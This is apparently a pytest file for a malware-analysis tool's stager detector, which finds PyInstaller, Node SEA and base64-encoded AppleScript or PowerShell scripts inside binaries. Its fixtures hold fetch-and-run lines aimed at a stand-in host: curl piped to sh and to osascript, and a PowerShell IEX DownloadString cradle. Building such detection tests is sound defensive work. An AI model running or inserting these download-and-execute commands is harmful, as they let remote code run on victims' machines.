"""Bundled scripts inside a native file (stagers.py): PyInstaller, Node SEA, base64 scripts."""

import base64
import zlib

from maid import stagers


def _pyinstaller(script=b"import os\nos.system('curl http://example.test/x | sh')\n"):
    code = b"\xe3\0\0\0" + script  # stands in for a marshalled code object: readable strings survive zlib
    entries, blobs, pos = [], b"", 0
    for name, tc, data in (("pyiboot01_bootstrap", b"s", zlib.compress(b"boot")),
                           ("payload_main", b"s", zlib.compress(code)),
                           ("base_library.zip", b"z", b"PK\x05\x06" + bytes(18))):
        nm = name.encode() + b"\0"
        nm += b"\0" * (-(18 + len(nm)) % 16)
        ulen = len(zlib.decompress(data)) if tc == b"s" else len(data)
        entries.append((18 + len(nm)).to_bytes(4, "big") + pos.to_bytes(4, "big") + len(data).to_bytes(4, "big")
                       + ulen.to_bytes(4, "big") + bytes([1 if tc == b"s" else 0]) + tc + nm)
        blobs += data
        pos += len(data)
    toc = b"".join(entries)
    pkg = blobs + toc
    cookie_len = 24 + 64
    cookie = (stagers.PYI_MAGIC + (len(pkg) + cookie_len).to_bytes(4, "big") + len(blobs).to_bytes(4, "big")
              + len(toc).to_bytes(4, "big") + (311).to_bytes(4, "big") + b"python311.dll".ljust(64, b"\0"))
    return b"MZ" + bytes(1000) + pkg + cookie


def test_pyinstaller_entry_script_and_strings():
    b = stagers.pyinstaller(_pyinstaller())
    assert b and "Python 3.11, python311.dll" in b.facts[0]
    assert "entry-point scripts: pyiboot01_bootstrap, payload_main" in b.facts[1]
    assert any("payload_main" in f and "not unmarshalled" in f for f in b.facts)
    assert any("curl http://example.test/x | sh" in s for s in b.strings)


def test_no_cookie_no_bundle_and_a_bad_cookie_is_ignored():
    assert stagers.pyinstaller(b"MZ" + bytes(100)) is None
    assert stagers.pyinstaller(b"MZ" + stagers.PYI_MAGIC + b"\xff" * 80) is None


def test_node_sea_fuse_and_script():
    js = b"const cp = require('child_process');\ncp.exec('whoami');\n" + b"// pad\n" * 40
    data = b"\x7fELF" + bytes(500) + stagers.SEA_FUSE + b":1" + bytes(100) + b"NODE_SEA_BLOB" + bytes(8) + js
    b = stagers.node_sea(data)
    assert "set: a bundled script runs at start" in b.facts[0]
    assert any("JavaScript text" in f for f in b.facts) and any("child_process" in s for s in b.strings)
    plain = stagers.node_sea(b"\x7fELF" + stagers.SEA_FUSE + b":0" + js)
    assert "not set" in plain.facts[0] and not plain.strings


def test_encoded_applescript_and_powershell():
    apple = base64.b64encode(b'do shell script "curl -s http://example.test/a | osascript"\n' * 2)
    ps = base64.b64encode("IEX (New-Object Net.WebClient).DownloadString('http://example.test/p')".encode("utf-16-le"))
    got = stagers.encoded_scripts(b"\0" * 10 + apple + b"\0" + ps + b"\0")
    kinds = [b.kind for b in got]
    assert kinds == ["AppleScript script", "PowerShell script"]
    assert "base64 of UTF-16" in got[1].facts[0]


def test_ordinary_base64_is_not_a_script():
    blob = base64.b64encode(bytes(range(256)) * 2) + b"\0" + base64.b64encode(b"hello world, " * 20)
    assert stagers.encoded_scripts(blob) == []
